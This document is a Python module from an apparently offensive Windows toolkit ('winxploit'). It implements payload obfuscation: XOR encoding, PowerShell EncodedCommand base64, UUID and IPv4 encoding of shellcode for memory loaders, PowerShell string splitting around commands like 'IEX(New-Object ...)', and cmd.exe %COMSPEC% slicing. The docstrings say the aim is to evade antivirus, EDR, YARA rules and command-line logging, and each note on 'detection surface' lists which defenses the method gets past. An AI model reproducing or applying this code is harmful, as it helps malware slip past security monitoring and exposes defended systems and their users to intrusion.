"""
winxploit.payload.encoder - Payload Encoding & Obfuscation Helpers
===================================================================

Provides encoding, encryption, and obfuscation routines for payload
data.  These transforms can be layered to evade static signature
detection while keeping the payload functionally equivalent.

Supported techniques:

- **XOR encoding** with arbitrary multi-byte keys.
- **PowerShell base64** (UTF-16LE encoded, ``-EncodedCommand`` compatible).
- **UUID encoding** of shellcode (``UuidFromStringA`` loader technique).
- **IPv4 encoding** of shellcode (for ``RtlIpv4StringToAddressA`` loaders).
- **PowerShell string obfuscation** via concatenation splitting.
- **cmd.exe environment-variable obfuscation** (``%COMSPEC%`` style slicing).

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import base64
import random
import string
import struct
import uuid
from typing import Sequence

# ---------------------------------------------------------------------------
# XOR encoding
# ---------------------------------------------------------------------------


def xor_encode(data: bytes, key: bytes) -> bytes:
    """XOR-encode *data* with a repeating multi-byte *key*.

    Args:
        data: Raw bytes to encode.
        key:  XOR key (1+ bytes).  The key is cycled over *data*.

    Returns:
        XOR-encoded bytes of the same length as *data*.

    Raises:
        ValueError: If *key* is empty.
    """
    if not key:
        raise ValueError("XOR key must not be empty")
    key_len = len(key)
    return bytes(b ^ key[i % key_len] for i, b in enumerate(data))


# ---------------------------------------------------------------------------
# PowerShell base64 encoding
# ---------------------------------------------------------------------------


def base64_encode_ps(command: str) -> str:
    """Encode a command string for ``powershell -EncodedCommand``.

    PowerShell expects UTF-16LE base64 for ``-EncodedCommand``.

    Args:
        command: The PowerShell command string.

    Returns:
        Base64-encoded UTF-16LE representation of *command*.
    """
    raw = command.encode("utf-16-le")
    return base64.b64encode(raw).decode("ascii")


# ---------------------------------------------------------------------------
# UUID encoding (shellcode -> list of UUIDs)
# ---------------------------------------------------------------------------


def uuid_encode(shellcode: bytes) -> list[str]:
    """Encode shellcode as a list of UUID strings.

    Each UUID encodes 16 bytes of shellcode.  The final chunk is
    right-padded with NOP (``0x90``) bytes if it is shorter than
    16 bytes.

    This technique is used with ``UuidFromStringA`` loader stubs to
    reconstruct shellcode in memory from seemingly benign UUID strings.

    Args:
        shellcode: Raw shellcode bytes.

    Returns:
        A list of UUID strings (``xxxxxxxx-xxxx-xxxx-xxxx-xxxxxxxxxxxx``).
    """
    uuids: list[str] = []
    for offset in range(0, len(shellcode), 16):
        chunk = shellcode[offset : offset + 16]
        # Pad to 16 bytes with NOPs
        if len(chunk) < 16:
            chunk = chunk + b"\x90" * (16 - len(chunk))
        # Construct a UUID from the raw 16 bytes
        u = uuid.UUID(bytes_le=chunk)
        uuids.append(str(u))
    return uuids


# ---------------------------------------------------------------------------
# IPv4 encoding (shellcode -> list of IPv4 addresses)
# ---------------------------------------------------------------------------


def ipv4_encode(shellcode: bytes) -> list[str]:
    """Encode shellcode as a list of IPv4 address strings.

    Each address encodes 4 bytes of shellcode.  The final chunk is
    right-padded with NOP (``0x90``) bytes if it is shorter than
    4 bytes.

    Used with ``RtlIpv4StringToAddressA`` loader stubs.

    Args:
        shellcode: Raw shellcode bytes.

    Returns:
        A list of dotted-quad IPv4 strings (e.g. ``"192.168.1.1"``).
    """
    addresses: list[str] = []
    for offset in range(0, len(shellcode), 4):
        chunk = shellcode[offset : offset + 4]
        if len(chunk) < 4:
            chunk = chunk + b"\x90" * (4 - len(chunk))
        a, b, c, d = struct.unpack("BBBB", chunk)
        addresses.append(f"{a}.{b}.{c}.{d}")
    return addresses


# ---------------------------------------------------------------------------
# PowerShell string obfuscation (concatenation splitting)
# ---------------------------------------------------------------------------


def string_obfuscate_ps(command: str) -> str:
    """Obfuscate a PowerShell command via random string concatenation.

    Splits the command into random-length fragments and reconstructs it
    using PowerShell string concatenation (``+`` operator), making static
    signature matching harder.

    Example::

        "IEX(New-Object ...)" ->
        "(('IE'+'X(Ne'+'w-Ob'+'ject ...)'))"

    Detection surface:
        - Concatenation patterns are flagged by mature AV/EDR.
        - Effective against simple YARA rules and grep-based detection.

    Args:
        command: The PowerShell command to obfuscate.

    Returns:
        An obfuscated PowerShell expression that evaluates to the
        original command.
    """
    if not command:
        return "''"

    fragments: list[str] = []
    i = 0
    while i < len(command):
        # Random fragment length between 2 and 6 characters
        frag_len = random.randint(2, min(6, len(command) - i))
        if frag_len < 1:
            frag_len = 1
        fragment = command[i : i + frag_len]
        # Escape single quotes within the fragment
        fragment = fragment.replace("'", "''")
        fragments.append(f"'{fragment}'")
        i += frag_len

    return "(" + "+".join(fragments) + ")"


# ---------------------------------------------------------------------------
# cmd.exe environment-variable obfuscation
# ---------------------------------------------------------------------------


def env_var_obfuscate_cmd(command: str) -> str:
    """Obfuscate a command for ``cmd.exe`` using environment variable slicing.

    Uses the ``%COMSPEC%`` environment variable (typically
    ``C:\\Windows\\system32\\cmd.exe``) to extract individual characters
    by index, then concatenates them with ``set`` and ``call`` to
    reconstruct the original command.

    This technique evades command-line logging tools that look for
    known strings in process creation events.

    Detection surface:
        - ``%COMSPEC%`` slicing is a known LOLBin technique.
        - Sysmon and advanced EDR can decode the obfuscation.
        - Effective against basic command-line auditing.

    Args:
        command: The cmd.exe command to obfuscate.

    Returns:
        An obfuscated ``cmd.exe`` command string that uses ``set``
        and ``call`` with ``%COMSPEC%`` character extraction.
    """
    # %COMSPEC% typically = C:\Windows\system32\cmd.exe
    # Character map: index -> character
    comspec_value = r"C:\Windows\system32\cmd.exe"
    char_map: dict[str, int] = {}
    for idx, ch in enumerate(comspec_value):
        lower = ch.lower()
        if lower not in char_map:
            char_map[lower] = idx

    # Build a random variable name
    var_name = "_" + "".join(random.choices(string.ascii_lowercase, k=4))

    parts: list[str] = []
    fallback_chars: list[str] = []

    for ch in command:
        lower = ch.lower()
        if lower in char_map:
            idx = char_map[lower]
            # Use %COMSPEC:~idx,1% to extract the character
            parts.append(f"%COMSPEC:~{idx},1%")
        else:
            # Characters not in COMSPEC are passed through directly
            parts.append(ch)

    # Build the obfuscated command using set and call
    payload_expr = "".join(parts)
    result = f'cmd /V:ON /C "set {var_name}={payload_expr}&& call echo %{var_name}% | cmd"'

    return result


# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------


def generate_xor_key(length: int = 16) -> bytes:
    """Generate a random XOR key of the given length.

    Args:
        length: Key length in bytes (default 16).

    Returns:
        Random bytes suitable for use with :func:`xor_encode`.
    """
    return bytes(random.randint(1, 255) for _ in range(length))


def xor_encode_with_stub(data: bytes, key: bytes | None = None) -> tuple[bytes, bytes]:
    """XOR-encode data and return both the encoded data and the key.

    If *key* is ``None``, a random 16-byte key is generated.

    Args:
        data: Raw bytes to encode.
        key:  Optional XOR key; generated if ``None``.

    Returns:
        A ``(encoded_data, key)`` tuple.
    """
    if key is None:
        key = generate_xor_key()
    encoded = xor_encode(data, key)
    return encoded, key
